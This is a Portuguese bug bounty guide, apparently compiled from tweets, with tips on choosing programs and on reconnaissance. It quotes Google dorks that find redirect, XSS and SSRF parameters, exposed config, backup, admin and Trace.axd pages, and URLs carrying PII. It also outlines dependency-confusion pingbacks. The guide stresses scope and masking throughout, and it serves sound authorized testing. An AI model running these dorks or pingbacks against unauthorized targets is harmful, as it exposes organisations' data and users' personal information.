*Resumo fiel do post:* @NahamSec: pro tip — deixe primeiro os programas mais antigos/inativos antes de sair ou recusar convites recentes.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 370. Plataformas começaram a mostrar quais programas cumprem SLO de triagem — use isso para escolher onde gastar tempo

**Categoria:** Programas, escopo e autorização

**Princípio e por que importa.** Tempo até a primeira resposta é parte do retorno esperado, não um detalhe. Escolher um programa com SLO visível reduz a 245 (fila morta) antes dela acontecer. Critério de seleção de programa, distinto de reputação do hunter (244).

**Quando se aplica.** Ao montar a lista de programas do trimestre.

**Como validar em alvo autorizado ou laboratório.** 1) Olhe os selos/SLO na plataforma que você usa. 2) Cruze com a última vez que aquele programa te respondeu. 3) Não trate SLO como garantia individual.

**Exemplo hipotético.** Hipótese: dois programas pagam parecido; um exibe SLO de triagem rápida e o outro acumula tickets seus sem resposta. Você prioriza o primeiro.

**Evidência e critério de sucesso.** O callout visível e a sua experiência, sem inventar estatística.

**Armadilha e falso positivo.** SLO rápido não perdoa relatório ruim (347).

**Fonte no X.** [@Bugcrowd — 03/07/2025 — post](https://x.com/Bugcrowd/status/1940749908908097977)

*Resumo fiel do post:* @Bugcrowd: estão dando mais transparência sobre o quanto os programas atendem às expectativas de triagem, com callouts na plataforma para programas que oferecem triagem mais rápida com base no SLO.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 383. Dork para achar programas ('submit vulnerability report', 'powered by bugcrowd/hackerone') — com exclusões para reduzir ruído

**Categoria:** Programas, escopo e autorização

**Princípio e por que importa.** Nem todo programa está no diretório da plataforma. Páginas próprias de /security e rods de VDP aparecem com essas frases. Seleção de onde caçar, distinto de SLO (370) e de convites (344).

**Quando se aplica.** Quando você busca programas novos ou VDP de empresas que ainda não listou.

**Como validar em alvo autorizado ou laboratório.** 1) Rode a query e leia a policy da página encontrada. 2) Confirme se é programa ativo, não um recorte de notícia (por isso o -inurl:news). 3) Não interprete uma página 'powered by' de um cliente da plataforma como convite para testar outro cliente.

**Exemplo hipotético.** Hipótese: empresa.example/security diz 'submit vulnerability report' e aponta um e-mail de VDP que não estava no H1 público.

**Evidência e critério de sucesso.** A URL da policy encontrada.

**Armadilha e falso positivo.** Página de notícia sobre bounty alheio é ruído. As exclusões do autor existem por isso.

**Fonte no X.** [@TakSec — 13/01/2023 — post](https://x.com/TakSec/status/1613989547284762624)

*Resumo fiel do post:* @TakSec: Google Dork para achar programas de bug bounty — "submit vulnerability report" | "powered by bugcrowd" | "powered by hackerone" -inurl:news -site:*.de. As duas exclusões reduzem ruído e podem ser removidas.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 399. Ficar in-scope e caçar o que é de alta severidade e ainda não foi reportado — as duas metades juntas, não uma só

**Categoria:** Programas, escopo e autorização

**Princípio e por que importa.** Só 'ficar in-scope' produz um volume de lows. Só 'caçar crit' fora da lista produz N/A. O post junta as duas restrições: dentro do mapa e no pedaço que ainda paga. O blog é complementar; não extraímos técnicas que estejam só nele. A decisão visível basta como critério de escolha (junto com 338 e 370).

**Quando se aplica.** Ao planejar a semana e ao recusar um desvio tentador para um host duvidoso.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o escopo. 2) Priorize classes que a policy paga bem e que ainda não saturaram (reports públicos, 360). 3) Não saia do mapa para 'forçar um crit'.

**Exemplo hipotético.** Hipótese: você deixa de lado um painel OOS tentador e aprofunda o export CSV in-scope, onde ainda não há report público de IDOR.

**Evidência e critério de sucesso.** A escolha anotada (escopo + classe) antes da sessão.

**Armadilha e falso positivo.** Alta severidade inventada no título (237) não cumpre esta dica.

**Fonte no X.** [@Bugcrowd — 11/01/2023 — post](https://x.com/Bugcrowd/status/1613199577762373632)

*Resumo fiel do post:* @Bugcrowd: fique in-scope E encontre as issues valiosas, de alta severidade e não duplicadas que fazem você ser pago, com a ajuda de um blog ligado. Há card/imagem; o texto visível já traz a tese dupla.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Reconhecimento e superfície

### 304. Dork inurl:return_to no próprio domínio: inventário de redirects e reflexões que já existem

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Parâmetros clássicos de retorno (return_to e similares) concentram redirects e reflexões. Um dork no domínio autorizado lista ocorrências indexadas sem você inventar paths. Inventário pontual, distinto da dork maior de vários sinônimos de redirect (382).

**Quando se aplica.** No início do mapa de um root já autorizado, antes de fuzzar às cegas.

**Como validar em alvo autorizado ou laboratório.** 1) Rode o dork só com o domínio in-scope. 2) Abra as URLs no seu laboratório e teste o parâmetro return_to com um canário seu (redirect ou reflexão). 3) Intensidade baixa.

**Exemplo hipotético.** Hipótese: login.alvo.example/?return_to=/home aparece no índice; return_to=https://seu-canario.lab redireciona.

**Evidência e critério de sucesso.** A query, a URL encontrada e o teste autorizado do parâmetro.

**Armadilha e falso positivo.** Resultados de outros programas ou de cache antigo não autorizam o teste. A imagem extra do post não foi transcrita.

**Fonte no X.** [@therceman — 19/09/2023 — post](https://x.com/therceman/status/1704186358229516339)

*Resumo fiel do post:* @therceman: Google Dork para URLs de open redirect ou XSS — Site:*.example.com inurl:return_to. Há imagem; usamos só a query nomeada no texto.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 317. Em app ASP.NET, /Trace.axd (e dorks inurl:trace.axd) pode expor o histórico de requests

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** O tracing do ASP.NET, se ligado em produção e acessível, lista URLs, query strings e às vezes cookies de pedidos recentes — um tesouro de sessão e de rotas internas. Inventário de um endpoint nomeado, distinto de phpinfo (255) e de config.env.js (265).

**Quando se aplica.** Em stacks que cheiram a ASP.NET (headers, extensões .aspx, cookies ASP.NET_SessionId).

**Como validar em alvo autorizado ou laboratório.** 1) Tente /Trace.axd nos hosts in-scope, com baixa intensidade. 2) Se abrir, capture um recorte mascarado (sua própria sessão, se aparecer). 3) Não varra a internet com o dork contra alvos fora do programa.

**Exemplo hipotético.** Hipótese: alvo.example/Trace.axd lista os últimos requests, inclusive um cookie de sessão da sua visita de teste.

**Evidência e critério de sucesso.** A URL, um print mascarado e a confirmação de que não há autenticação de admin.

**Armadilha e falso positivo.** Trace desligado (404) não é achado. Não colete cookies de outros usuários para reuso.

**Fonte no X.** [@therceman — 06/09/2023 — post](https://x.com/therceman/status/1699490743792857461)

*Resumo fiel do post:* @therceman aponta exposição em ASP.NET no endpoint /Trace.axd e lista dorks: inurl:"trace.axd" ext:axd, intext:"Requests to this" ext:axd, e a variante com "Application".

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 325. Dependency confusion: se o código importa um pacote que não existe no registro público, isso já é o relatório — o pingback é evidência mínima

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Instaladores resolvem o nome no registro público quando o pacote interno não está pinado a um registry privado. Um nome interno inexistente no npm/PyPI é um convite a quem registrar primeiro. A decisão ética importa: o post fala em 'claim' + pingback. No bounty autorizado, a evidência preferível é provar que o nome não existe e que o lockfile o puxaria — publicar malware não é necessário e pode violar a política.

**Quando se aplica.** Em package.json, requirements.txt, go.mod ou lockfiles de repositórios in-scope ou de builds que o programa autoriza inspecionar.

**Como validar em alvo autorizado ou laboratório.** 1) Extraia nomes importados. 2) Busque-os no registro público. 3) Se não existirem, documente o nome e o arquivo. 4) Só publique um pacote vazio com pingback se a política permitir explicitamente; senão, pare na ausência + caminho de instalação.

**Exemplo hipotético.** Hipótese: o package.json do frontend in-scope depende de @alvo/internal-utils, que não existe no npm. Você reporta o nome e o trecho, sem publicar um trojan.

**Evidência e critério de sucesso.** O manifesto e a busca no registro mostrando 404.

**Armadilha e falso positivo.** Publicar um pacote com callback em nome da empresa, sem autorização clara, pode ser visto como ataque à cadeia de suprimentos — não como PoC educado.

**Fonte no X.** [@therceman — 13/05/2023 — post](https://x.com/therceman/status/1657311979197939715)

*Resumo fiel do post:* @therceman: verifique o código por bibliotecas/módulos importados; confira se existem nos registros públicos (ex.: npm); se não existirem, tente reivindicá-los e colocar um callback de pingback.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 328. CodePen, JSFiddle, pastebin e editores online indexam snippets com o nome da empresa — dorkue o domínio autorizado

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Devs colam configs, tokens de sandbox e hosts internos em snippets públicos. O índice desses sites é um arquivo paralelo ao GitHub. Distinto de 357 (hosts internos no GitHub precisam de cadeia) e de 014 (JS no Wayback): aqui o corpus é o editor/pastebin nomeado.

**Quando se aplica.** Na fase de OSINT do programa, só com o domínio/nome que está no escopo ou claramente ligado à organização.

**Como validar em alvo autorizado ou laboratório.** 1) Monte dorks site:codepen.io (e similares) com o domínio autorizado. 2) Abra os hits e anote hosts, keys mascaradas e endpoints. 3) Não use credenciais encontradas — reporte o vazamento.

**Exemplo hipotético.** Hipótese: um pen público contém api-staging.alvo.example e um token de demo. Você reporta a URL do pen e o valor mascarado.

**Evidência e critério de sucesso.** A query, o link do snippet e o dado mascarado.

**Armadilha e falso positivo.** Snippet de um fã ou de outra empresa com nome parecido é FP. Confirme a relação com o alvo.

**Fonte no X.** [@therceman — 02/01/2023 — post](https://x.com/therceman/status/1609861503007563777)

*Resumo fiel do post:* @therceman: use editores online (jsfiddle, codepen, codebeautify) ou pastebins no recon para achar informação sensível da empresa. Dork exemplo: site:codepen.io "tesla.com", podendo acrescentar test, api, demo. Créditos a @TakSec.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 334. Parâmetros escondidos existem: uma ferramenta como Arjun (ou equivalente) descobre query strings que a UI não mostra

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Handlers costumam ler debug, admin, preview, lang ou callback mesmo quando o formulário não os envia. Descobrir o nome é metade do IDOR/XSS/OR. Distinto de 'adicione parâmetros no feeling' (thin): aqui a tese é enumerar nomes de query de forma sistemática no endpoint já autorizado.

**Quando se aplica.** Em rotas autenticadas da sua conta e em páginas públicas in-scope, com intensidade baixa.

**Como validar em alvo autorizado ou laboratório.** 1) Escolha um endpoint que você já usa. 2) Rode a enumeração de parâmetros só contra esse host, com wordlist razoável e delay. 3) Para cada nome novo que altera a resposta, anote o efeito. 4) Respeite rate limits.

**Exemplo hipotético.** Hipótese: GET /account aceita ?preview=true e devolve campos que a UI esconde, ainda na sua conta.

**Evidência e critério de sucesso.** O parâmetro novo e a diferença de resposta, sem varrer a internet.

**Armadilha e falso positivo.** Ferramenta não é achado. Enumeração agressiva vira abuso.

**Fonte no X.** [@therceman — 01/06/2022 — post](https://x.com/therceman/status/1532083932275023874)

*Resumo fiel do post:* @therceman: você pode usar a ferramenta Python Arjun para descobrir query parameters ocultos em endpoints. Link apontado para o repo s0md3v/Arjun.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 355. Recon que só olha HTTP 200 deixa loot para trás: faça flyover de todos os hosts da sua wordlist curada

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** 401, 403, 302, timeouts e páginas de login em hosts 'mortos' são superfície. Filtrar só 200 na primeira passada joga fora admin panels, staging e APIs autenticadas. A 270 pede para guardar hosts inalcançáveis para SSRF. Esta pede para não descartar os que respondem, só porque não são 200.

**Quando se aplica.** Depois de enumerar hosts/paths, antes de montar o mapa final.

**Como validar em alvo autorizado ou laboratório.** 1) Colete status de todos os hosts/paths da lista curada (baixa intensidade). 2) Separe 401/403/3xx/5xx para inspeção manual. 3) Não trate um 403 genérico da CDN como achado.

**Exemplo hipotético.** Hipótese: admin.alvo.example devolve 403 com um formulário de login oculto no HTML; o filtro 'só 200' nunca teria aberto essa página.

**Evidência e critério de sucesso.** A tabela de status e o host interessante que não era 200.

**Armadilha e falso positivo.** Flyover ≠ scan agressivo de portas da internet. Mantenha o ritmo e o escopo.

**Fonte no X.** [@stokfredrik — 16/05/2019 — post](https://x.com/stokfredrik/status/1128938252189294592)

*Resumo fiel do post:* @stokfredrik: se você só se apoia em 200s no recon, está perdendo. Sempre faça flyover de todos os domínios com a wordlist curada — é ali que está o loot.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 358. Hosts internos da empresa no GitHub são informação: em geral você precisa encadear (por exemplo com SSRF) para ter o que reportar

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** hostname.internal num gist não é, sozinho, um bug pago na maioria das políticas. Vira evidência de impacto quando um sink autorizado (SSRF, XSS, log) demonstra alcance ou dado. Evita o relatório 'encontrei um hostname no GitHub'. Distinto de 275 (GitLab /explore com segredo visível) e de 357 (SSRF cego).

**Quando se aplica.** Depois de achar hostnames, IPs RFC1918 ou URLs de staging em repos públicos ligados ao alvo.

**Como validar em alvo autorizado ou laboratório.** 1) Anote o achado como inteligência, não como report. 2) Procure um sink autorizado que consiga falar com aquele host. 3) Se não houver sink, avalie se a política aceita information disclosure isolada.

**Exemplo hipotético.** Hipótese: um repo cita redis.prod.interno:6379. Sem SSRF que o alcance, você guarda a nota; com um preview que devolve um PONG, nasce o relatório.

**Evidência e critério de sucesso.** O link do repo e, se houver, a cadeia com o sink.

**Armadilha e falso positivo.** Não escaneie a rede interna da empresa a partir da sua casa só porque o hostname vazou.

**Fonte no X.** [@Yassineaboukir — 08/09/2021 — post](https://x.com/Yassineaboukir/status/1435629578693775363)

*Resumo fiel do post:* @Yassineaboukir: os hosts internos da empresa estão no GitHub na maior parte das vezes; isso é informação simples, então você precisa encadear, por exemplo com SSRF, para ter algo a reportar.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 360. Dork em reports públicos do HackerOne com o domínio do alvo: XSS 'já corrigida' e open redirects ainda vivos viram gadget

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** O arquivo público de reports é um mapa de parâmetros e de correções incompletas. A 223 pede para ler o trabalho de outros hunters; esta dá a query concreta e dois usos (bypass do fix, gadget de OR para SSRF). A 364 fala do mercado de bypass de correção em geral. Aqui o corpus é o HackerOne indexado.

**Quando se aplica.** Quando o alvo tem (ou teve) programa no H1 com reports públicos.

**Como validar em alvo autorizado ou laboratório.** 1) Substitua o domínio no dork pelo host autorizado. 2) Leia os reports públicos. 3) Reteste o parâmetro hoje, na sua conta. 4) Se um OR antigo ainda funciona, use-o só como gadget em sinks autorizados (SSRF), com canário seu.

**Exemplo hipotético.** Hipótese: um report de 2019 cita /login?next=. O next ainda redireciona; você o encadeia no preview SSRF do app atual, apontando ao seu canário.

**Evidência e critério de sucesso.** O link do report público, o reteste atual e a cadeia se houver.

**Armadilha e falso positivo.** Não copie o PoC de outro hunter como se fosse o seu. Não teste hosts que aparecem no report mas estão fora do seu escopo atual.

**Fonte no X.** [@TakSec — 09/01/2023 — post](https://x.com/TakSec/status/1612497976957763584)

*Resumo fiel do post:* @TakSec ensina um Google Dork de XSS divulgada publicamente: site:hackerone.com inurl:reports intext:"<target>.com", para (1) contornar XSS previamente 'corrigida' e (2) escalar SSRF com open redirects não patchados.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 361. Dork de parâmetros clássicos de XSS (q, s, search, query, lang, keyword) no domínio autorizado

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A indexação já listou onde o alvo aceita busca e idioma. É inventário, não um payload. Mais amplo que return_to (304) e distinto dos parâmetros de redirect (382).

**Quando se aplica.** No começo do mapa, para achar reflexões óbvias que a SPA atual escondeu da UI.

**Como validar em alvo autorizado ou laboratório.** 1) Rode o dork só no domínio in-scope. 2) Teste cada parâmetro com um canário, na sua sessão. 3) Intensidade baixa.

**Exemplo hipotético.** Hipótese: /old-search?q=test ainda reflete q no HTML de um microsite indexado.

**Evidência e critério de sucesso.** A URL indexada e a reflexão autorizada.

**Armadilha e falso positivo.** Resultados de outros sites no mesmo grupo econômico podem estar fora do escopo.

**Fonte no X.** [@TakSec — 30/01/2023 — post](https://x.com/TakSec/status/1620103605767536643)

*Resumo fiel do post:* @TakSec: Google Dork de XSS com inurl:q= | inurl:?s= | inurl:search= | inurl:query= | inurl:lang= | inurl:keyword= combinado com inurl:& e site:example.com, para achar parâmetros comuns vulneráveis a XSS.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 362. Dork não acha open redirect sozinho: abra o resultado, confirme o Location e só então troque o destino para um canário seu

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Indexação ≠ vulnerabilidade. O passo que falta — e que o post escreve — é a verificação manual da troca de destino. Complementa as dorks 304/382 com o procedimento de confirmação.

**Quando se aplica.** Depois de qualquer dork de parâmetro de redirect.

**Como validar em alvo autorizado ou laboratório.** 1) Abra a URL indexada. 2) Observe se há Location ou meta refresh. 3) Troque o destino para o seu canário. 4) Encadeie só se houver sink (SSRF, OAuth) e autorização.

**Exemplo hipotético.** Hipótese: /out?url=https://docs.alvo.example redireciona; /out?url=https://seu-canario.lab também.

**Evidência e critério de sucesso.** Os dois Location.

**Armadilha e falso positivo.** Redirect para o próprio domínio pode ser feature. Impacto precisa de cadeia ou de política que aceite OR isolado.

**Fonte no X.** [@TakSec — 21/12/2023 — post](https://x.com/TakSec/status/1737891614918607182)

*Resumo fiel do post:* @TakSec descreve o fluxo: substitua example.com pelo domínio alvo; revise os resultados; teste as URLs para redirecionamento; se redirecionar, mude a URL para outra; se funcionar, achou open redirect. Também testa SSRF e XSS e encadeia para impacto maior.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 368. Amass no default não é 'usei Amass': configurar a ferramenta muda o mapa de subdomínios

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Ferramenta sem API keys, fontes e wordlists adequadas reproduz o mesmo conjunto raso que todo mundo já viu. A tese visível é: não fique no default. Não transcrevemos o passo a passo do Medium. Registramos a decisão metodológica e marcamos o artigo como fonte complementar.

**Quando se aplica.** Quando o seu mapa de subdomínios parece idêntico ao de qualquer scan público.

**Como validar em alvo autorizado ou laboratório.** 1) Leia o artigo ligado se for aplicar a ferramenta. 2) Compare um run default com um run configurado só nos hosts autorizados. 3) Documente fontes/config sem vazar chaves. 4) Intensidade baixa.

**Exemplo hipotético.** Hipótese: o default devolve 40 nomes já conhecidos; com fontes ativas, aparecem dois hosts de staging in-scope que o default não viu.

**Evidência e critério de sucesso.** As duas listas e a config (sem segredos).

**Armadilha e falso positivo.** Mais nomes não autorizam varrer o que está fora do programa.

**Fonte no X.** [@intigriti — 24/10/2026 — post](https://x.com/intigriti/status/2113919430597955656)

*Resumo fiel do post:* @intigriti destaca um artigo: a maioria dos hunters instala o Amass e roda com as configurações padrão; o pesquisador explica como configurar e usar de fato para obter enumeração significativamente melhor. Link complementar no tweet.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 374. Dork de API docs (apidocs, swagger, api-explorer) no domínio autorizado descobre superfícies que a UI não mostra

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Swagger/OpenAPI publicados por engano listam rotas, parâmetros e às vezes ambientes. É mapa, não exploit. Inventário específico de documentação viva, distinto de RTFM do produto (305) e de wordlist de repo (273).

**Quando se aplica.** Em qualquer organização que exponha /swagger, /api-docs ou similares em algum host do programa.

**Como validar em alvo autorizado ou laboratório.** 1) Rode o dork só no domínio in-scope e tente os paths óbvios. 2) Se o spec abrir sem auth, anote as rotas. 3) Teste as rotas com as suas contas, não com dados de terceiros. 4) Spec com token de exemplo entra mascarado no relatório.

**Exemplo hipotético.** Hipótese: staging.alvo.example/swagger/index.html lista POST /internal/export.

**Evidência e critério de sucesso.** A URL do spec e uma rota confirmada.

**Armadilha e falso positivo.** Swagger de um produto open-source no mesmo domínio de docs públicos pode ser intencional.

**Fonte no X.** [@TakSec — 31/03/2023 — post](https://x.com/TakSec/status/1641837345845710852)

*Resumo fiel do post:* @TakSec: Google Dork de API docs — inurl:apidocs | inurl:api-docs | inurl:swagger | inurl:api-explorer site:"example.com" — para descobrir endpoints de API escondidos.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 375. site:alvo.* lista o nome em outros TLDs — marcas esquecem o .net, o .io e o país vizinho

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** O programa lista .com; o marketing registrou .net e um admin subiu um painel lá. O curinga de TLD no índice mostra essas cópias. Distinto de permutações de subdomínio (266): aqui a variável é o TLD, não o label esquerdo.

**Quando se aplica.** Na hora de montar o inventário de roots, antes de assumir que só existe o domínio da policy.

**Como validar em alvo autorizado ou laboratório.** 1) Busque site:marca.* e variações. 2) Confirme propriedade (certificado, conteúdo, menção na policy). 3) Pergunte ao programa se o TLD extra está no escopo antes de testar pesado (299).

**Exemplo hipotético.** Hipótese: a policy cita alvo.com; alvo.net serve o mesmo login de staging.

**Evidência e critério de sucesso.** A busca e o host encontrado, com o pedido de esclarecimento de escopo se necessário.

**Armadilha e falso positivo.** target.* devolve muita coisa não relacionada (target.com.br de outra empresa). Confirme a marca.

**Fonte no X.** [@TakSec — 04/08/2023 — post](https://x.com/TakSec/status/1687501532261167104)

*Resumo fiel do post:* @TakSec: Google Dork 'All the TLDs' — site:target.* 

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 376. ext:php inurl:& no domínio autorizado acha páginas PHP que já recebem parâmetros — candidatos a reflexão e lógica

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Arquivos PHP indexados que já têm query string são a interseção entre 'ainda existe um backend clássico' e 'já aceita input'. É um recorte mais fino do que só ext:php (394). A 394 lista superfícies PHP. Esta exige a presença de parâmetros na URL indexada.

**Quando se aplica.** Em alvos com stack mista ou legado PHP ainda no índice.

**Como validar em alvo autorizado ou laboratório.** 1) Rode o dork só no domínio in-scope. 2) Abra as URLs no laboratório e identifique os parâmetros. 3) Teste reflexão/lógica com canário, sem fuzz pesado.

**Exemplo hipotético.** Hipótese: /legacy/search.php?q=test&lang=en ainda está no índice e q reflete no HTML.

**Evidência e critério de sucesso.** A URL indexada e o teste autorizado do parâmetro.

**Armadilha e falso positivo.** PHP de um blog de marketing no mesmo domínio pode estar fora do que o programa considera assets de produto.

**Fonte no X.** [@TakSec — 12/02/2023 — post](https://x.com/TakSec/status/1624843809480937472)

*Resumo fiel do post:* @TakSec: Google Dork PHP + parâmetros de input — ext:php inurl:& site:target.com — para achar alvos suculentos para testes posteriores.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 377. Dork de parâmetros clássicos de SSRF (http, proxy, html, data, resource) no domínio autorizado

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Quem indexou ?proxy= ou ?resource= já apontou um fetch server-side candidato. A dork não prova SSRF; aponta onde começar o teste da 357. Inventário de nomes, distinto dos aliases de localhost (263) e do hop file:// (327).

**Quando se aplica.** No mapa inicial, em paralelo às dorks de XSS e OR.

**Como validar em alvo autorizado ou laboratório.** 1) Rode só no domínio in-scope. 2) Para cada parâmetro, peça um canário HTTP seu. 3) Interprete DNS-only com honestidade (279, 357).

**Exemplo hipotético.** Hipótese: /preview?resource=https://docs.alvo.example existe no índice; resource=https://seu-canario.lab gera um GET no canário.

**Evidência e critério de sucesso.** A URL e o log do canário.

**Armadilha e falso positivo.** Parâmetro 'http' no path pode ser só um artigo sobre HTTP. Confirme o fetch.

**Fonte no X.** [@TakSec — 02/08/2023 — post](https://x.com/TakSec/status/1686764591660081152)

*Resumo fiel do post:* @TakSec: Google Dork de SSRF — inurl:http | inurl:proxy= | inurl:html= | inurl:data= | inurl:resource= com inurl:& e site:target.com.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 378. Dork inurl:config|env|setting|backup|admin no domínio autorizado — alta densidade de painéis e resíduos

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Essas palavras concentram painéis, arquivos de ambiente e cópias. É um atalho de inventário, não uma wordlist infinita. Distinto de config.env.js (265) e de Trace.axd (317): aqui o mecanismo é a busca indexada por tokens de path.

**Quando se aplica.** Na primeira passada de um root novo, com calma para não abrir tudo que o índice devolver.

**Como validar em alvo autorizado ou laboratório.** 1) Rode o dork no domínio in-scope. 2) Abra os hits com baixa intensidade. 3) Segredos visíveis entram mascarados no relatório; backups não se baixam em massa.

**Exemplo hipotético.** Hipótese: /backup/settings.bak no índice contém um DSN. Você reporta a URL e um recorte mascarado.

**Evidência e critério de sucesso.** O hit e o dado mascarado, ou o painel admin sem autenticação se for o caso.

**Armadilha e falso positivo.**  /admin que redireciona para login não é achado.

**Fonte no X.** [@TakSec — 01/08/2023 — post](https://x.com/TakSec/status/1686407799771947009)

*Resumo fiel do post:* @TakSec: Google Dork de keywords de alta porcentagem — inurl:config | inurl:env | inurl:setting | inurl:backup | inurl:admin | inurl:php site:example.com.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 379. site:*.*.*.alvo.com revela subdomínios profundos que o site:alvo.com comum esconde

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** O índice trata a profundidade do hostname como camadas. Pedir três (ou mais) labels à esquerda força o motor a mostrar hosts do tipo a.b.c.alvo.com que uma busca rasa não prioriza. Distinto de permutações (266) e de TLD (375): a variável é a profundidade do FQDN já existente.

**Quando se aplica.** Em organizações grandes, depois do enum passivo padrão.

**Como validar em alvo autorizado ou laboratório.** 1) Varie o número de *. no dork, só com o domínio autorizado. 2) Confirme resolução e escopo. 3) Inclua no mapa mesmo os que dão 403 (355).

**Exemplo hipotético.** Hipótese: site:*.*.*.alvo.example revela ci.us-east.interno.alvo.example, ausente nas listas rasas.

**Evidência e critério de sucesso.** A query e o hostname encontrado.

**Armadilha e falso positivo.** Nem todo motor honra múltiplos *. FP e ruído são comuns; confirme o host.

**Fonte no X.** [@TakSec — 03/08/2023 — post](https://x.com/TakSec/status/1687127998737403905)

*Resumo fiel do post:* @TakSec: Google Dork de deep subdomains — site:*.*.*.target.com.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 380. URLs indexadas com email=, phone=, name= ou user= são candidatas a PII em query string e a IDOR

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** PII na query vaza em logs, Referer e cache. Além do disclosure, esses parâmetros costumam ser identificadores fracos para IDOR. Inventário de PII-em-URL, distinto de IDOR genérico e de dorks de busca (361).

**Quando se aplica.** Na revisão de superfície pública do programa.

**Como validar em alvo autorizado ou laboratório.** 1) Rode o dork no domínio in-scope. 2) Se a URL mostrar PII de terceiros já no índice, reporte o disclosure com recorte mascarado — não paginar a lista. 3) Se for a sua PII, teste se trocar o valor lê a de outra conta que você controla.

**Exemplo hipotético.** Hipótese: /profile?email=voce@lab.example está indexado; ?email=outra@lab.example (sua segunda conta) devolve o perfil dela.

**Evidência e critério de sucesso.** A URL indexada (PII mascarada) e, se houver, o IDOR entre contas suas.

**Armadilha e falso positivo.** Não use o dork para coletar e-mails de usuários reais.

**Fonte no X.** [@TakSec — 16/09/2025 — post](https://x.com/TakSec/status/1967981244555383250)

*Resumo fiel do post:* @TakSec: Google Dork de dados sensíveis — inurl:email= | inurl:phone= | inurl:name= | inurl:user= com inurl:& e site:example.com.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

